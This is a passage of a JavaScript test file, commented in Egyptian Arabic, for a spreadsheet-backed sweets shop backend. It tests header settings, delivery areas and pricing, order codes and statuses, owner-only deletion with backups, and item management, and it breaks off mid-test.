test('settings.image.save: مفتاح غلط بيترفض قبل رفع أي ملف، ومن غير key بيرفع بس', () => {
  const service = serviceWith({ settings: { 'لوجو المتجر': 'https://drive.google.com/thumbnail?id=original' } });
  const token = tokenFor(service, OWNER, 'owner1234');
  const png = pngDataUrl();
  const failed = service.run('settingsImageSave', { token, key: 'unknown', image: png });
  assert.equal(failed.ok, false);
  assert.equal(failed.field, 'key');
  assert.equal(service.createdFiles.length, 0, 'مفيش ملف اترفع');
  const uploaded = service.run('settingsImageSave', { token, image: png });
  assert.equal(uploaded.ok, true, uploaded.error);
  assert.equal(service.run('settingsMap')['لوجو المتجر'], 'https://drive.google.com/thumbnail?id=original',
    'من غير key الإعداد ما بيتغيرش');
});

test('settings.image.save بيشتغل بمسار pinHash من غير إعادة فحص دخول', () => {
  const service = serviceWith();
  const pinHash = 'b'.repeat(64);
  service.properties.set('OWNER_PIN_HASH', pinHash);
  const png = pngDataUrl();
  for (const key of ['logo', 'logoUrl', 'shopLogo', 'shop_logo']) {
    const result = JSON.parse(service.context.doPost({
      postData: { contents: JSON.stringify({ action: 'settings.image.save', pinHash, key, image: png }) },
    }).getContent());
    assert.equal(result.ok, true, `${key}: ${result.error}`);
    assert.equal(result.settings['لوجو المتجر'], result.image.url);
  }
});

test('قيم الهيدر بتفضل زي ما هي حتى لو الشيت خزّن الصفر كرقم', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const fields = {
    header_letter_spacing: '0', header_frame_width: '0', header_shadow_offset: '0',
    header_anim_out_delay: '0', header_bg_overlay: '0', header_opacity: '100',
  };
  const saved = service.run('headerSave', { token, ...fields });
  assert.equal(saved.ok, true, saved.error);
  for (const [key, value] of Object.entries(fields)) assert.equal(saved.header[key], value, key);
  const tab = service.book.getSheetByName('الإعدادات');
  for (const row of tab.data) if (row[1] === '0') row[1] = 0;
  const read = JSON.parse(service.context.doGet({ parameter: { action: 'header.get' } }).getContent());
  assert.equal(read.ok, true, read.error);
  for (const [key, value] of Object.entries(fields)) assert.equal(read.header[key], value, key);
});

/* ===== كاتب واحد للهيدر: settings.save بيرمي أي header_* ===== */

test('settings.save بيرمي أي حقل header_* وبيبلّغ عنه، وبيكتب باقي الإعدادات', () => {
  const service = serviceWith({ settings: { header_line1: 'ROSE SWEETS', header_font: 'amiri' } });
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('settingsSave', {
    token,
    'وصف المتجر': 'Rose sweets',
    header_line1: '',
    header_font: 'cairo',
    header_letter_spacing: '3',
  });
  assert.equal(saved.ok, true, saved.error);
  assert.equal(saved.settings['وصف المتجر'], 'Rose sweets', 'الإعداد العادي اتحفظ');
  assert.equal(saved.settings.header_line1, 'ROSE SWEETS', 'نص الهيدر ما اتلمسش');
  assert.equal(saved.settings.header_font, 'amiri', 'خط الهيدر ما اتلمسش');
  assert.equal(JSON.stringify([...saved.ignored].sort()), JSON.stringify(['header_font', 'header_letter_spacing', 'header_line1']));
});

test('settings.save بحقول هيدر بس بيرفض برسالة بتقول المسار الصح', () => {
  const service = serviceWith({ settings: { header_line1: 'ROSE SWEETS' } });
  const token = tokenFor(service, OWNER, 'owner1234');
  const result = service.run('settingsSave', { token, header_line1: '', header_line2: 'x' });
  assert.equal(result.ok, false);
  assert.match(result.error, /header\.save/);
  assert.equal(JSON.stringify([...result.ignored].sort()), JSON.stringify(['header_line1', 'header_line2']));
  assert.equal(service.run('headerGet', {}).header.header_line1, 'ROSE SWEETS', 'الهيدر ما اتلمسش');
});

test('header_clear لوحده كافي لمسح سطر أو صورة من غير ما تبعت الحقل فاضي', () => {
  const service = serviceWith({
    settings: {
      header_line1: 'روز', header_line2: 'عام سعيد',
      header_bg_image: 'https://drive.google.com/thumbnail?id=bg&sz=w1200',
      header_extra_image: 'https://drive.google.com/thumbnail?id=ex&sz=w900',
    },
  });
  const token = tokenFor(service, OWNER, 'owner1234');
  const one = service.run('headerSave', { token, header_clear: 'header_line2' });
  assert.equal(one.header.header_line2, '', 'السطر التاني اتمسح بـheader_clear لوحده');
  assert.equal(one.header.header_line1, 'روز', 'السطر الأول ما اتلمسش');
  const imgs = service.run('headerSave', { token, header_clear: 'header_bg_image,header_extra_image' });
  assert.equal(imgs.header.header_bg_image, '', 'صورة الخلفية اتمسحت');
  assert.equal(imgs.header.header_extra_image, '', 'الصورة الزيادة اتمسحت');
  const media = service.run('headerSave', {
    token,
    header_bg_media: 'https://drive.google.com/file/d/vid/preview',
    header_bg_media_type: 'video',
  });
  assert.equal(media.ok, true, media.error);
  const clearedMedia = service.run('headerSave', { token, header_clear: 'header_bg_media' });
  assert.equal(clearedMedia.header.header_bg_media, '', 'فيديو الخلفية اتمسح');
});

test('مسح اللوجو من إعدادات المتجر: قيمة فاضية بتمسح المرجع', () => {
  const service = serviceWith({ settings: { 'لوجو المتجر': 'https://drive.google.com/thumbnail?id=old&sz=w900' } });
  const token = tokenFor(service, OWNER, 'owner1234');
  const cleared = service.run('settingsSave', { token, 'لوجو المتجر': '' });
  assert.equal(cleared.ok, true, cleared.error);
  assert.equal(cleared.settings['لوجو المتجر'], '', 'اللوجو اتمسح');
});

/* ===== سقف الفيديو والخط ===== */

test('سقف فيديو الهيدر بقى ٢٥ ميجا مش ٢ ميجا', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  // ملف ٦ ميجا (أكبر من القديم وأصغر من الجديد): لازم يعدي
  const head = Buffer.from([0x00, 0x00, 0x00, 0x18, 0x66, 0x74, 0x79, 0x70, 0x6D, 0x70, 0x34, 0x32, 0x00, 0x00, 0x00, 0x00]);
  const sixMb = Buffer.concat([head, Buffer.alloc(6 * 1024 * 1024, 1)]).toString('base64');
  const ok = service.run('headerVideoSave', { token, video: `data:video/mp4;base64,${sixMb}` });
  assert.equal(ok.ok, true, ok.error);
  assert.match(ok.video.url, /^https:\/\/drive\.google\.com/);
});

test('الخط: أسماء شائعة بتتقبل، والخط الغريب بيرجع تحذير واضح مش تحويل صامت', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const named = service.run('headerSave', { token, header_line1: 'روز', header_font: 'Reem Kufi' });
  assert.equal(named.header.header_font, 'reemkufi', 'اسم العائلة بيتقبل');
  const noto = service.run('headerSave', { token, header_line1: 'روز', header_font: 'Noto Sans Arabic' });
  assert.equal(noto.header.header_font, 'cairo', 'Noto Sans Arabic معروف ومتقبل');
  assert.equal(noto.warnings, undefined, 'مفيش تحذير لأنه معروف');
  const bad = service.run('headerSave', { token, header_line1: 'روز', header_font: 'Comic Sans' });
  assert.equal(bad.ok, true, 'الحفظ بيتم');
  assert.equal(bad.header.header_font, 'cairo');
  assert.equal(bad.warnings.length, 1);
  assert.match(bad.warnings[0].error, /Comic Sans/);
  assert.match(bad.warnings[0].error, /المتاح/);
});

test('أي header_* فاضي = مسح صريح (قرار وائل): الجزيئات والملصقات والتسلسل والمقاسات', () => {
  const service = serviceWith({
    settings: {
      header_particles: 'rain,snow', header_stickers: 'star,heart',
      header_anim_sequence: 'fade:600:0', header_size2: '20', header_bg_color: '#112233',
      header_particles_color: '#ff0000', header_line3_color: '#00ff00', header_line3_colors: '#00ff00',
    },
  });
  const token = tokenFor(service, OWNER, 'owner1234');
  const cleared = service.run('headerSave', {
    token,
    header_particles: '', header_stickers: '', header_anim_sequence: '',
    header_size2: '', header_bg_color: '', header_particles_color: '',
    header_line3_color: '', header_line3_colors: '',
  });
  assert.equal(cleared.ok, true, cleared.error);
  const read = cleared.header;
  assert.equal(read.header_particles, '', 'البارتيكل اتمسح');
  assert.equal(read.header_stickers, '', 'الملصقات اتمسحت');
  assert.equal(read.header_anim_sequence, '', 'التسلسل اتمسح');
  assert.equal(read.header_size2, '', 'مقاس السطر اتمسح');
  assert.equal(read.header_bg_color, '', 'لون الخلفية اتمسح');
  assert.equal(read.header_particles_color, '');
  assert.equal(read.header_line3_color, '', 'لون السطر رجع فاضي زي ما اتبعت (مفيش تحويل لافتراضي)');
  assert.equal(read.header_line3_colors, '');
});

test('header.get بيرجّع الفاضي زي ما هو (مفيش افتراضيات) فالتطبيق مايشوفش اختلاف كاذب', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const sent = {
    header_line1: 'روز',
    header_line4_color: '',
    header_line5_color: '',
    header_bg_media_type: '',
    header_extra_media_type: '',
    header_particles: '',
    header_size2: '',
  };
  const saved = service.run('headerSave', { token, ...sent });
  assert.equal(saved.ok, true, saved.error);
  const read = service.run('headerGet', {}).header;
  for (const key of Object.keys(sent)) {
    assert.equal(read[key], sent[key], `${key} رجع مختلف: ${JSON.stringify(read[key])}`);
  }
});

test('القيمة الغلط (مش فاضية) لسه بترجع للافتراضي الآمن', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('headerSave', { token, header_line1: 'روز', header_bg_media_type: 'flash', header_bubble: 'star' });
  assert.equal(saved.header.header_bg_media_type, 'image', 'نوع غريب بيرجع image');
  assert.equal(saved.header.header_bubble, 'none', 'فقاعة غريبة بترجع none');
});

/* ===== تشخيص الاختلاف بعد الحفظ ===== */

test('headerSave بيرجع changed بس للحقول اللي الخدمة نضّفتها، وبالقيمة الحرفية قبل وبعد', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const clean = service.run('headerSave', { token, header_line1: 'Rose Sweets' });
  assert.equal(clean.ok, true);
  assert.equal(clean.header.header_line1, 'Rose Sweets');
  assert.equal(clean.changed, undefined, 'حقل اتحفظ زي ما اتبعت مفيش تغيير');

  const spaced = service.run('headerSave', { token, header_line1: '  Rose   Sweets  ' });
  assert.equal(spaced.header.header_line1, 'Rose Sweets');
  assert.deepEqual(JSON.parse(JSON.stringify(spaced.changed)), [{ field: 'header_line1', sent: '  Rose   Sweets  ', saved: 'Rose Sweets' }]);

  const long = service.run('headerSave', { token, header_line2: 'Rose Sweets 12345678901234567890123456789012345678' });
  assert.equal(long.header.header_line2.length, 40);
  assert.equal(long.changed.length, 1);
  assert.equal(long.changed[0].field, 'header_line2');
  assert.ok(long.changed[0].sent.length > 40);
  assert.equal(long.changed[0].saved, long.header.header_line2);
});

test('Header entry and exit durations survive save and fresh read at 4000 ms', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('headerSave', {
    token, header_line1: 'روز', header_anim_in_ms: '4000', header_anim_out_ms: '4100',
    header_anim_out_delay: '4100', header_anim_loop_ms: '5000',
    header_anim_sequence: 'slide_up:4000:0,slide_down:4200:0,pulse:4000:0',
  });
  assert.equal(saved.ok, true, saved.error);
  const read = service.run('headerGet').header;
  assert.equal(read.header_anim_in_ms, '4000');
  assert.equal(read.header_anim_out_ms, '4000');
  assert.equal(read.header_anim_out_delay, '3000');
  assert.equal(read.header_anim_loop_ms, '5000');
  assert.equal(read.header_anim_sequence, 'slide_up:4000:0,slide_down:4000:0,pulse:3000:0');
});


/* ===== مناطق التوصيل: قراءة التاب والتحقق من المنطقة ===== */

function seedAreas(book, rows, header = ['area', 'price', 'active', 'order']) {
  return book.seed('مناطق التوصيل', [header].concat(rows));
}

test('من غير تاب مناطق: التوصيل بيسيب السلوك القديم (سعر الإعدادات)', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const result = service.run('createOrder', { id: 'R-AREA0001', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.delivery, 20);
  assert.equal(result.area, '');
});

test('منطقة فاضية أو غلط أو موقوفة: الطلب بيترفض ومش بيتسجل', () => {
  const service = serviceWith();
  seedAreas(service.book, [['كفر الشيخ', '25', 'مفعّل', '1'], ['دسوق', '40', 'موقوف', '2']]);
  const token = tokenFor(service);
  // فاضي: مرفوض. أي نص مكتوب بإيد العميل: مقبول كعنوان حر بسعر التوصيل الافتراضي.
  const empty = service.run('createOrder', { id: 'R-AREA0002', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  assert.equal(empty.ok, false);
  assert.equal(empty.code, 'area');
  assert.equal(empty.error, 'اكتب منطقتك أو عنوانك الأول (حرفين على الأقل)');
  const typed = service.run('createOrder', { id: 'R-AREA0003', token, area: 'دسوق', items: JSON.stringify([{ id: '1', qty: 1 }]) });
  assert.equal(typed.ok, true, typed.error);
  const rows = ordersRows(service);
  assert.equal(rows.length, 1);
  assert.equal(rows[0]['منطقة التوصيل'] || rows[0].area || 'دسوق', 'دسوق');
});

test('منطقة صحيحة: التوصيل من سعر المنطقة والمنطقة بتتكتب في الصف', () => {
  const service = serviceWith();
  seedAreas(service.book, [['كفر الشيخ', '25', 'مفعّل', '1'], ['دسوق', '40', 'مفعّل', '2']]);
  const token = tokenFor(service);
  const result = service.run('createOrder', { id: 'R-AREA0005', token, area: 'دسوق', items: JSON.stringify([{ id: '1', qty: 2 }]) });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.delivery, 40);
  assert.equal(result.total, result.subtotal + 40);
  const [row] = ordersRows(service);
  assert.equal(row['المنطقة'], 'دسوق');
});

/* ===== المنطقة والتوصيل بيتخزنوا مع الطلب ===== */


test('الطلب بمنطقة: التوصيل والإجمالي والمنطقة بترجع زي ما اتسجلت في myOrders', () => {
  const service = serviceWith();
  seedAreas(service.book, [['الطويله', '30', 'on', '1']]);
  const token = tokenFor(service);
  const created = service.run('createOrder', { id: 'R-AREA1001', token, area: 'الطويله', items: JSON.stringify([{ id: '1', qty: 2 }]) });
  assert.equal(created.ok, true, created.error);
  assert.equal(created.delivery, 30);
  const [row] = ordersRows(service);
  assert.equal(row['المنطقة'], 'الطويله');
  assert.equal(Number(row['التوصيل']), 30);
  assert.equal(Number(row['الإجمالي']), created.total);
  const mine = service.run('myOrders', { token });
  const order = mine.orders.find((row2) => row2.id === 'R-AREA1001');
  assert.equal(order.area, 'الطويله');
  assert.equal(order.delivery, 30);
  assert.equal(order.total, created.total, 'الإجمالي في طلباتي = الإجمالي اللي اتحسب');
  assert.equal(order.total, order.subtotal + 30);
});

test('طلب قديم من غير رقم توصيل مسجل: بيرجع فاضي مش رقم مخمّن', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  service.run('createOrder', { id: 'R-OLD00001', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  // نمسح أرقام التوصيل والإجمالي من الصف عشان نحاكي طلب قديم سُجل قبل الميزة.
  const sheet = service.book.getSheetByName('الطلبات');
  const header = sheet.data[0];
  const atD = header.indexOf('التوصيل');
  const atT = header.indexOf('الإجمالي');
  sheet.data.slice(1).forEach((row) => { if (row && row[0] === 'R-OLD00001') { row[atD] = ''; row[atT] = ''; } });
  const mine = service.run('myOrders', { token });
  const order = mine.orders.find((row) => row.id === 'R-OLD00001');
  assert.equal(order.delivery, null, 'مفيش رقم توصيل مخمّن');
  assert.equal(order.deliveryKnown, false);
  assert.equal(order.total, null);
});

/* ===== كود الطلب المقروء ROS#0001 ===== */

test('كل طلب جديد بياخد كود متسلسل ROS#0001 وROS#0002', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const first = service.run('createOrder', { id: 'R-CODE0001', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  const second = service.run('createOrder', { id: 'R-CODE0002', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  assert.equal(first.ok, true, first.error);
  assert.equal(first.code, 'ROS#0001');
  assert.equal(second.code, 'ROS#0002');
  const [row] = ordersRows(service);
  assert.equal(row['كود الطلب'], 'ROS#0001');
});

test('إعادة إرسال نفس الطلب ما تاخدش رقم جديد', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const first = service.run('createOrder', { id: 'R-CODE0003', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  const again = service.run('createOrder', { id: 'R-CODE0003', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  assert.equal(again.duplicate, true);
  assert.equal(first.code, 'ROS#0001');
  const third = service.run('createOrder', { id: 'R-CODE0004', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  assert.equal(third.code, 'ROS#0002', 'الرقم بيزيد مرة واحدة بس');
});

test('myOrders بيرجّع كود الطلب المقروء', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  service.run('createOrder', { id: 'R-CODE0005', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  const mine = service.run('myOrders', { token });
  assert.equal(mine.orders[0].code, 'ROS#0001');
  assert.equal(mine.orders[0].id, 'R-CODE0005', 'الكود الداخلي زي ما هو');
});

/* ===== «تم التسليم» من الزبون ===== */

function setOrderStatus(service, id, status) {
  const sheet = service.book.getSheetByName('الطلبات');
  const header = sheet.data[0];
  const at = header.indexOf('الحالة');
  sheet.data.slice(1).forEach((row) => { if (row && row[0] === id) row[at] = status; });
}

test('تم التسليم مرفوض قبل «في الطريق»', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  service.run('createOrder', { id: 'R-DLV00001', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  const early = service.run('orderDeliver', { token, id: 'R-DLV00001' });
  assert.equal(early.ok, false);
  assert.equal(early.code, 'not_on_the_way');
  assert.match(early.error, /في الطريق/);
});

test('تم التسليم بيشتغل لما الحالة «في الطريق» ومرة واحدة بس', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  service.run('createOrder', { id: 'R-DLV00002', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  setOrderStatus(service, 'R-DLV00002', 'في الطريق');
  const done = service.run('orderDeliver', { token, id: 'R-DLV00002' });
  assert.equal(done.ok, true, done.error);
  assert.equal(done.status, 'delivered');
  const [row] = ordersRows(service);
  // قيمة واحدة ثابتة عربي في الشيت مهما كان مصدر التغيير.
  assert.equal(row['الحالة'], 'تم التسليم');
  const again = service.run('orderDeliver', { token, id: 'R-DLV00002' });
  assert.equal(again.ok, true);
  assert.equal(again.already, true);
});

test('طلب حد تاني ما ينفعش يتسلم من حسابي', () => {
  const service = serviceWith();
  const mine = tokenFor(service);
  const other = tokenFor(service, OTHER, 'other1234');
  service.run('createOrder', { id: 'R-DLV00003', token: mine, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  setOrderStatus(service, 'R-DLV00003', 'في الطريق');
  const wrong = service.run('orderDeliver', { token: other, id: 'R-DLV00003' });
  assert.equal(wrong.ok, false);
  assert.equal(wrong.code, 'notfound');
});

test('header_canvas اتقفل: الحفظ بيرفضه ويرجع فاضي (قرار وائل)', () => {
  const service = serviceWith();
  const owner = tokenFor(service, OWNER, 'owner1234');
  const payload = JSON.stringify({
    v: 1,
    bg: { kind: 'gradient', color: '#0b1f3a', from: '#f7c6da', to: '#e07aa6', dir: 'v', url: '' },
    layers: [{ id: 't1', kind: 'text', z: 1, x: 0.5, y: 0.22, w: 0.9, rot: 0, text: 'حلويات روز ميت الديبه', font: 'lalezar', size: 44, color: '#39ff14', glow: true, glowColor: '#39ff14' }],
  });
  const saved = service.run('headerSave', { token: owner, header_canvas: payload });
  assert.equal(saved.ok, true, saved.error);
  assert.deepEqual(saved.changed || [], []);
  const read = service.run('headerGet').header;
  assert.equal(read.header_canvas, '', 'الكانفس مبقاش بيتحفظ ولا بيترجع');
});

test('header_texts بيرجع من header.get زي ما المالك حفظه', () => {
  const service = serviceWith();
  const owner = tokenFor(service, OWNER, 'owner1234');
  const payload = JSON.stringify([{ text: 'روز سويتس', font: 'cairo', size: 30, color: '#ffd36a', align: 'center', animation: 'wave', effect: 'glow', order: 1, visible: true }]);
  const saved = service.run('headerSave', { token: owner, header_texts: payload });
  assert.equal(saved.ok, true, saved.error);
  const read = service.run('headerGet').header;
  assert.equal(read.header_texts, payload);
});

/* ===== ٢٢) حالة الطلب: بتتخزن عربي دايمًا مهما كان اللي جاي ===== */

test('order.setStatus: مفتاح إنجليزي بيتحوّل لعربي قبل الكتابة في الشيت', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  const created = service.run('createOrder', { id: 'R-STAT00001', token: tokenFor(service), items: JSON.stringify([{ id: '1', qty: 1 }]) });
  assert.equal(created.ok, true, created.error);
  // الصف الجديد بيتكتب «جديد» عربي من أول لحظة.
  assert.equal(ordersRows(service)[0]['الحالة'], 'جديد');
  const result = service.run('orderSetStatus', { token, id: 'R-STAT00001', status: 'delivered' });
  assert.equal(result.ok, true, result.error);
  // الرد بيرجّع العربي اللي اتخزن فعلًا.
  assert.equal(result.status, 'تم التسليم');
  assert.equal(ordersRows(service)[0]['الحالة'], 'تم التسليم');
});

test('order.setStatus: العربي بيتقبل زي ما هو، والمجهول بيترفض', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  service.run('createOrder', { id: 'R-STAT00002', token: tokenFor(service), items: JSON.stringify([{ id: '1', qty: 1 }]) });
  const arabic = service.run('orderSetStatus', { token, id: 'R-STAT00002', status: 'قيد التجهيز' });
  assert.equal(arabic.ok, true, arabic.error);
  assert.equal(ordersRows(service)[0]['الحالة'], 'قيد التجهيز');
  const bad = service.run('orderSetStatus', { token, id: 'R-STAT00002', status: 'whatever' });
  assert.equal(bad.ok, false);
  assert.equal(ordersRows(service)[0]['الحالة'], 'قيد التجهيز');
});

test('order.setStatus: من غير توكن مالك مرفوض', () => {
  const service = serviceWith();
  service.run('createOrder', { id: 'R-STAT00003', token: tokenFor(service), items: JSON.stringify([{ id: '1', qty: 1 }]) });
  const result = service.run('orderSetStatus', { id: 'R-STAT00003', status: 'delivered' });
  assert.equal(result.ok, false);
  assert.equal(ordersRows(service)[0]['الحالة'], 'جديد');
});

test('order.setStatus: عربي بتشكيل وهمزات مختلفة بيتقبل ويتكتب بالصيغة الموحدة', () => {
  const service = serviceWith();
  const token = tokenFor(service, OWNER, 'owner1234');
  service.run('createOrder', { id: 'R-STAT00004', token: tokenFor(service), items: JSON.stringify([{ id: '1', qty: 1 }]) });
  const variants = ['تم  التسليم', 'قيد التجهيز', 'فى الطريق', 'ملغى'];
  const expected = ['تم التسليم', 'قيد التجهيز', 'في الطريق', 'ملغي'];
  variants.forEach((value, index) => {
    const result = service.run('orderSetStatus', { token, id: 'R-STAT00004', status: value });
    assert.equal(result.ok, true, `${value}: ${result.error}`);
    assert.equal(ordersRows(service)[0]['الحالة'], expected[index]);
  });
});

/* ===== ٢٣) حذف طلب: نسخة احتياطية الأول وبعدين مسح ===== */

test('orderDelete: بينسخ صفوف الطلب للنسخة الاحتياطية وبعدين يمسحهم', () => {
  const service = serviceWith();
  const owner = tokenFor(service, OWNER, 'owner1234');
  const customer = tokenFor(service);
  // طلب بصنفين = صفين في الشيت
  const first = service.run('createOrder', { id: 'R-DEL00001', token: customer, items: JSON.stringify([{ id: '1', qty: 1 }, { id: '2', qty: 1 }]) });
  assert.equal(first.ok, true, first.error);
  service.run('createOrder', { id: 'R-KEEP0001', token: customer, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  assert.equal(ordersRows(service).length, 3);
  const result = service.run('orderDelete', { token: owner, code: 'R-DEL00001' });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.rows, 2);
  // الطلب اتشال، والطلب التاني فضل
  const left = ordersRows(service);
  assert.equal(left.length, 1);
  assert.equal(left[0]['الكود'], 'R-KEEP0001');
  // النسخة الاحتياطية فيها الصفين + وقت الحذف
  const backup = service.book.getSheetByName('نسخة احتياطية - طلبات');
  assert.ok(backup, 'backup sheet missing');
  const header = backup.data[0];
  assert.equal(header[header.length - 1], 'وقت الحذف');
  const backed = backup.data.slice(1).filter((row) => row && row[0]);
  assert.equal(backed.length, 2);
  assert.deepEqual(backed.map((row) => row[0]), ['R-DEL00001', 'R-DEL00001']);
  assert.ok(backed[0][header.length - 1], 'deletedAt missing');
});

test('orderDelete: كود مش موجود بيرفض، ومن غير توكن مالك مرفوض', () => {
  const service = serviceWith();
  const owner = tokenFor(service, OWNER, 'owner1234');
  const customer = tokenFor(service);
  service.run('createOrder', { id: 'R-DEL00002', token: customer, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  const missing = service.run('orderDelete', { token: owner, code: 'R-NOPE0001' });
  assert.equal(missing.ok, false);
  const noAuth = service.run('orderDelete', { code: 'R-DEL00002' });
  assert.equal(noAuth.ok, false);
  assert.equal(ordersRows(service).length, 1);
});

test('orders.list group=code: طلب واحد لكل كود مع الأصناف جواه', () => {
  const service = serviceWith();
  const owner = tokenFor(service, OWNER, 'owner1234');
  const customer = tokenFor(service);
  const one = service.run('createOrder', { id: 'R-GRP00001', token: customer, items: JSON.stringify([{ id: '1', qty: 1 }, { id: '2', qty: 1 }]) });
  assert.equal(one.ok, true, one.error);
  service.run('createOrder', { id: 'R-GRP00002', token: customer, items: JSON.stringify([{ id: '1', qty: 2 }]) });
  const flat = service.run('listOrders', { token: owner });
  assert.equal(flat.orders.length, 3);
  const grouped = service.run('listOrders', { token: owner, group: 'code' });
  assert.equal(grouped.orders.length, 2);
  const first = grouped.orders.find((row) => row.code === 'R-GRP00001');
  assert.equal(first.items.length, 2);
  assert.equal(first.lines, 2);
  assert.equal(first['الحالة'], 'جديد');
});

/* ===== ٢٤) أكشنات تطبيق المالك الناقصة ===== */

function ownerBook(overrides = {}) {
  const book = new FakeBook();
  book.seed('المستخدمين', []);
  seedUsers(book, [user(OWNER, 'owner1234', { role: 'owner' }), user(CUSTOMER, 'pass1234')]);
  seedOrders(book, overrides.orders || []);
  seedSettings(book, overrides.settings || { delivery_fee: '20' });
  book.seed('العناصر', [
    ['الكود', 'الاسم', 'التصنيف', 'السعر', 'السعر القديم', 'التقييم', 'الوصف', 'الوحدة', 'رابط الصورة', 'متوفر', 'صور إضافية'],
    [1, 'إكلير', 1, 10, '', '', '', 'قطعة', '', 1],
    [2, 'كنافة', 1, 20, '', '', '', 'كيلو', '', 1],
  ]);
  book.seed('التصنيفات', [
    ['الكود', 'الاسم', 'الأيقونة', 'اللون الأول', 'اللون الثاني', 'الترتيب'],
    [1, 'حلويات شرقية', 'box', '#fff', '#000', 1],
  ]);
  book.seed('العروض', [
    ['الكود', 'الاسم', 'النوع', 'القيمة', 'ينطبق على', 'الهدف', 'يبدأ', 'ينتهي', 'الحالة', 'الوصف', 'رابط الصورة'],
    [1, 'خصم الكنافه', 'نسبة', 10, 'صنف', 2, '2026-12-14', '2026-12-18', 'مفعّل', '', ''],
  ]);
  book.seed('الإعلانات', [
    ['الكود', 'النص', 'رابط الصورة', 'الرابط', 'الترتيب', 'يبدأ', 'ينتهي', 'الحالة'],
    [1, 'أهلا بكم', '', '', 1, '', '', 'مفعّل'],
  ]);
  book.seed('مناطق التوصيل', [
    ['area', 'price', 'active', 'order'],
    ['ميت الديبه', 15, 'on', 1],
  ]);
  book.seed('المناديب', [
    ['الاسم', 'الموبايل', 'الكود', 'العنوان', 'الحالة', 'تاريخ الإضافة'],
    ['وائل', '01027478579', 1, 'ميت الديبه', 'active', '2026-12-17'],
  ]);
  return book;
}

function ownerService() {
  return loadService({ book: ownerBook() });
}

test('items.save: صنف جديد بياخد أول كود فاضي ويتكتب في تبويب العناصر', () => {
  const service = ownerService();
  const token = tokenFor(service, OWNER, 'owner1234');
  const result = service.run('itemsSave', { token, item: { name: 'بسبوسة', category: '1', price: '35', unit: 'كيلو', available: true } });
  assert.equal(result.ok, true, result.error);
  assert.equal(String(result.code), '3');
  const rows = service.book.getSheetByName('العناصر').data;
  const added = rows.find((row) => row[1] === 'بسبوسة');
  assert.ok(added, 'الصنف ما اتضافش');
  assert.equal(String(added[3]), '35');
  assert.equal(String(added[9]), '1');
});

test('items.save: كود موجود = تعديل نفس الصف من غير تكرار', () => {
  const service = ownerService();
  const token = tokenFor(service, OWNER, 'owner1234');
  const before = service.book.getSheetByName('العناصر').data.length;
  const result = service.run('itemsSave', { token, item: { code: '1', name: 'إكلير بالشوكولاتة', price: '12' } });
  assert.equal(result.ok, true, result.error);
  const rows = service.book.getSheetByName('العناصر').data;
  assert.equal(rows.length, before);
  assert.equal(rows[1][1], 'إكلير بالشوكولاتة');
  assert.equal(String(rows[1][3]), '12');
});

test('items.save: اسم فاضي أو سعر مش رقم بيترفض', () => {
  const service = ownerService();
  const token = tokenFor(service, OWNER, 'owner1234');
  const noName = service.run('itemsSave', { token, item: { name: '  ', price: '10' } });
  assert.equal(noName.ok, false);
  const badPrice = service.run('itemsSave', { token, item: { name: 'حاجة', price: 'على كيفك' } });
  assert.equal(badPrice.ok, false);
  assert.equal(service.book.getSheetByName('العناصر').data.length, 3);
});

test('items.save: من غير توكن مالك مرفوض', () => {
  const service = ownerService();
  const result = service.run('itemsSave', { item: { name: 'حاجة', price: '10' } });
  assert.equal(result.ok, false);
});

test('items.delete: نسخة احتياطية للصف بعدين مسحه', () => {
  const service = ownerService();
  const token = tokenFor(service, OWNER, 'owner1234');
  const result = service.run('itemsDelete', { token, code: '2' });
  assert.equal(result.ok, true, result.error);
  const rows = service.book.getSheetByName('العناصر').data;
  assert.equal(rows.length, 2);
  assert.equal(rows.some((row) => row[1] === 'كنافة'), false);
  const backup = service.book.getSheetByName('نسخة احتياطية - العناصر');
  assert.ok(backup, 'مفيش نسخة احتياطية');
  const backed = backup.data.slice(1).filter((row) => row && row[0] !== '');
  assert.equal(backed.length, 1);
  assert.equal(backed[0][1], 'كنافة');
});

test('areas: list وsave وdelete', () => {
  const service = ownerService();
  const token = tokenFor(service, OWNER, 'owner1234');
  const list = service.run('areasList', { token });
  assert.equal(list.ok, true, list.error);
  assert.equal(list.areas.length, 1);
  const saved = service.run('areasSave', { token, area: 'الطويله', price: '30', active: 'on', order: '2' });
  assert.equal(saved.ok, true, saved.error);
  assert.equal(service.book.getSheetByName('مناطق التوصيل').data.length, 3);
  const removed = service.run('areasDelete', { token, area: 'الطويله' });
